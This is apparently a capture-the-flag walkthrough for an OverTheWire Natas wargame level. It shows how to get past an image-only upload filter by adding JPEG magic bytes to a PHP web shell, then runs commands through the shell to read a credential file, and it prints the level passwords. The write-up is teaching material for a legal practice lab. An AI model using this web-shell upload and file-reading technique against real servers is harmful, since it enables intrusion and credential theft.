# How to solve
The only difference from the previous level is that we need to mask the php file as an JPEG file using the image header(magic bytes)
# Commands used
First, we need to create a file with the image header and submit it:

``` shell
curl -u natas13:g8ba0olAzaSJuyS4gnmbdVVigAICLG1k \
    -F "filename=shell.php" \
    -F "uploadedfile=@shell.php" \
    http://natas13.natas.labs.overthewire.org/index.php
```

and the output is:

``` html
<html>
<head>
<!-- This stuff in the header has nothing to do with the level -->
<link rel="stylesheet" type="text/css" href="http://natas.labs.overthewire.org/css/level.css">
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/jquery-ui.css" />
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/wechall.css" />
<script src="http://natas.labs.overthewire.org/js/jquery-1.9.1.js"></script>
<script src="http://natas.labs.overthewire.org/js/jquery-ui.js"></script>
<script src=http://natas.labs.overthewire.org/js/wechall-data.js></script><script src="http://natas.labs.overthewire.org/js/wechall.js"></script>
<script>var wechallinfo = { "level": "natas13", "pass": "g8ba0olAzaSJuyS4gnmbdVVigAICLG1k" };</script></head>
<body>
<h1>natas13</h1>
<div id="content">
For security reasons, we now only accept image files!<br/><br/>

The file <a href="upload/ekno9zagwe.php">upload/ekno9zagwe.php</a> has been uploaded<div id="viewsource"><a href="index-source.html">View sourcecode</a></div>
</div>
</body>
</html>
```

So now we need to cat the content of the `/etc/natas_webpass/natas14` file that contains the password:

``` shell
./scripts/simple_curl_script.sh 13 g8ba0olAzaSJuyS4gnmbdVVigAICLG1k "" upload/ekno9zagwe.php?c=cat%20/etc/natas_webpass/natas14
```

and the output is:

``` txt
????A0xXu2x9FW8rb8OSQ4ei6n5VBbLUz8h8
```

# Password for the next level
A0xXu2x9FW8rb8OSQ4ei6n5VBbLUz8h8
